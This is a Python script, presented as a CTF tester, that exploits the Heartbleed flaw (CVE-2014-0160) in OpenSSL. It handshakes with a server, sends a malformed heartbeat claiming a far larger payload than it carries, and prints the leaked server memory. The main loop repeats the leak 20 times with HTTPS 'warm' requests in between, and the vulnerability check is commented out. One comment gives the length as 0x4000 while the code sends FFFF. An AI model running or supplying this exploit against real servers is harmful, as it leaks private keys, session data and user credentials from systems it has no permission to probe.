#!/usr/bin/env python3
"""
Heartbleed CTF tester (Python 3)
================================

This script performs a minimal TLS handshake (ClientHello -> ... -> ServerHelloDone)
then sends a malformed TLS Heartbeat request with a length much larger than the
actual payload. Vulnerable OpenSSL servers (CVE-2014-0160) will reply with extra
bytes copied from their process memory.

USAGE (authorized targets only):
  python3 Heartbleed_CTF_Script.py <host> [-p 443] [--timeout 5] [--dump out.bin]

Notes:
- This is a teaching/CTF tool. Use only against systems you own or have explicit
  permission to test.
- No external libraries required.
- The script mirrors the classic Heartbleed PoC flow, updated to Python 3 and
  with clearer output and argument handling.
"""

import argparse
import select
import socket
import sys
import time
from typing import Optional, Tuple

from anyio import sleep


# ---------------------------------------------------------------------------
# Utilities
# ---------------------------------------------------------------------------

def h2b(hex_multiline: str) -> bytes:
    """Convert a multi-line hex string into raw bytes."""
    compact = "".join(hex_multiline.split())
    return bytes.fromhex(compact)


def hexdump(data: bytes, width: int = 16) -> str:
    """Return a classic hexdump string."""
    lines = []
    for off in range(0, len(data), width):
        chunk = data[off: off + width]
        hexpart = " ".join(f"{b:02X}" for b in chunk).ljust(width * 3 - 1)
        asciipart = "".join(chr(b) if 32 <= b <= 126 else "." for b in chunk)
        lines.append(f"{off:04x}: {hexpart}  {asciipart}")
    return "\n".join(lines)


def hex_to_ascii_only(data: bytes):
    lines = []
    for off in range(0, len(data), 16):
        chunk = data[off: off + 16]
        asciipart = "".join(chr(b) if 32 <= b <= 126 else "." for b in chunk)
        lines.append(asciipart)
    return "".join(lines)


def recvall(sock: socket.socket, length: int, timeout: float = 5.0) -> Optional[bytes]:
    """Read exactly `length` bytes or return None on timeout/EOF."""
    end_time = time.time() + timeout
    data = bytearray()
    remain = length
    while remain > 0:
        rtime = end_time - time.time()
        if rtime <= 0:
            return None
        r, _, _ = select.select([sock], [], [], min(5.0, rtime))
        if sock in r:
            chunk = sock.recv(remain)
            if not chunk:
                return None
            data += chunk
            remain -= len(chunk)
    return bytes(data)


def recv_tls_record(sock: socket.socket, timeout: float = 5.0) -> Tuple[Optional[int], Optional[int], Optional[bytes]]:
    """
    Receive one TLS record.
    Returns (type, version, payload) or (None, None, None) on error.

    TLS record header: 1 byte type, 2 bytes version, 2 bytes length.
    """
    hdr = recvall(sock, 5, timeout)
    if hdr is None:
        print("[!] EOF/timeout receiving record header")
        return None, None, None

    typ = hdr[0]
    ver = int.from_bytes(hdr[1:3], "big")
    ln = int.from_bytes(hdr[3:5], "big")

    payload = recvall(sock, ln, timeout)
    if payload is None:
        print("[!] EOF/timeout receiving record payload")
        return None, None, None

    print(f"[<] TLS record: type=0x{typ:02x} ver=0x{ver:04x} len={len(payload)}")
    return typ, ver, payload


# ---------------------------------------------------------------------------
# TLS messages (hex blobs)
# ---------------------------------------------------------------------------
# A generic TLS 1.1 ClientHello with heartbeat extension enabled.
# Works against many lab/CTF targets. You can tweak ciphers/versions if needed.
CLIENT_HELLO = h2b(
    """
    16 03 02 00 dc 01 00 00 d8 03 02 53 43 5b 90 9d 9b 72 0b bc
    0c bc 2b 92 a8 48 97 cf bd 39 04 cc 16 0a 85 03 90 9f 77 04
    33 d4 de 00 00 66 c0 14 c0 0a c0 22 c0 21 00 39 00 38 00 88
    00 87 c0 0f c0 05 00 35 00 84 c0 12 c0 08 c0 1c c0 1b 00 16
    00 13 c0 0d c0 03 00 0a c0 13 c0 09 c0 1f c0 1e 00 33 00 32
    00 9a 00 99 00 45 00 44 c0 0e c0 04 00 2f 00 96 00 41 c0 11
    c0 07 c0 0c c0 02 00 05 00 04 00 15 00 12 00 09 00 14 00 11
    00 08 00 06 00 03 00 ff 01 00 00 49 00 0b 00 04 03 00 01 02
    00 0a 00 34 00 32 00 0e 00 0d 00 19 00 0b 00 0c 00 18 00 09
    00 0a 00 16 00 17 00 08 00 06 00 07 00 14 00 15 00 04 00 05
    00 12 00 13 00 01 00 02 00 03 00 0f 00 10 00 11 00 23 00 00
    00 0f 00 01 01
    """
)

# Base Heartbeat request body: type(1)=1(request) + payload_length(2)=0x4000 (16 KiB) + payload(0 bytes)
# We'll wrap it in a TLS record using the *server's* version to avoid BadVersion alerts.
HEARTBEAT_MSG_BODY = b"\x01\xFF\xFF"  # 01 | 40 00


# ---------------------------------------------------------------------------
# Exploit flow
# ---------------------------------------------------------------------------

def send_client_hello(sock: socket.socket) -> None:
    print("[>] Sending ClientHello…")
    sock.sendall(CLIENT_HELLO)


def wait_for_server_hello_done(sock: socket.socket) -> Optional[int]:
    """Read records until we see a Handshake message of type 0x0E (ServerHelloDone).
    Return the last seen TLS version (e.g., 0x0302) to be reused in the Heartbeat record.
    """
    last_ver = None
    print("[ ] Waiting for ServerHello…")
    while True:
        typ, ver, pay = recv_tls_record(sock, timeout=10.0)
        if typ is None:
            print("[!] Server closed connection or timed out before ServerHelloDone")
            return None
        last_ver = ver
        # Handshake records have type 22 (0x16). First byte of payload is handshake message type.
        if typ == 0x16 and len(pay) >= 1 and pay[0] == 0x0E:  # ServerHelloDone
            print("[+] Got ServerHelloDone")
            return last_ver


def build_heartbeat_record(tls_version: int) -> bytes:
    """
    Build a malformed TLS Heartbeat record using the negotiated server version.
    Record header: content_type(1)=0x18, version(2), length(2).
    Payload: HEARTBEAT_MSG_BODY (claims 16 KiB, actually 0 bytes payload).
    """
    content_type = b"\x18"  # Heartbeat
    ver_bytes = tls_version.to_bytes(2, "big")
    payload = HEARTBEAT_MSG_BODY
    rec_len = len(payload).to_bytes(2, "big")
    record = content_type + ver_bytes + rec_len + payload
    return record


def send_heartbeat_and_read(sock: socket.socket, tls_version: int, dump_path: Optional[str]) -> bool:
    hb_record = build_heartbeat_record(tls_version)
    print(f"[>] Sending malformed Heartbeat (ver=0x{tls_version:04x})…")
    sock.sendall(hb_record)

    while True:
        typ, ver, pay = recv_tls_record(sock, timeout=10.0)
        if typ is None:
            print("[!] No heartbeat response received — likely not vulnerable (or filtered)")
            return False

        if typ == 0x18:  # Heartbeat
            print("[+] Received Heartbeat response")
            # print(hexdump(pay))
            print(hex_to_ascii_only(pay))
            # if len(pay) > 3:
            #     print("\n[!!!] VULNERABLE: server returned more data than requested!")
            #     if dump_path:
            #         with open(dump_path, "wb") as f:
            #             f.write(pay)
            #         print(f"[+] Raw heartbeat payload saved to: {dump_path}")
            #     return True
            # else:
            #     print("[ ] Server processed request but did not return extra data.")
            #     return False

        if typ == 0x15:  # Alert
            print("[ ] Received TLS Alert — likely not vulnerable")
            return False

        # Ignore other record types and continue reading

import requests
def warm_https_requests(host, port=8443):
    requests.get(f"https://{host}:{port}/warm",
                 headers={"Connection":"close"},
                 verify=False, timeout=4.0)


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def main() -> int:
    ap = argparse.ArgumentParser(description="Heartbleed (CVE-2014-0160) CTF tester — authorized use only")
    ap.add_argument("host", help="target hostname or IP")
    ap.add_argument("-p", "--port", type=int, default=443, help="target TCP port (default: 443)")
    ap.add_argument("--timeout", type=float, default=5.0, help="socket timeout in seconds (default: 5)")
    ap.add_argument("--dump", metavar="FILE", help="save raw heartbeat response payload to FILE")
    args = ap.parse_args()

    addr = (args.host, args.port)
    print(f"[*] Connecting to {addr[0]}:{addr[1]} …")

    for i in range(20):
        warm_https_requests(args.host, args.port)
        with socket.create_connection(addr, timeout=args.timeout) as s:
            send_client_hello(s)
            ver = wait_for_server_hello_done(s)
            if ver is None:
                return 2
            vulnerable = send_heartbeat_and_read(s, ver, args.dump)
            # return 0 if vulnerable else 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user")
        sys.exit(130)
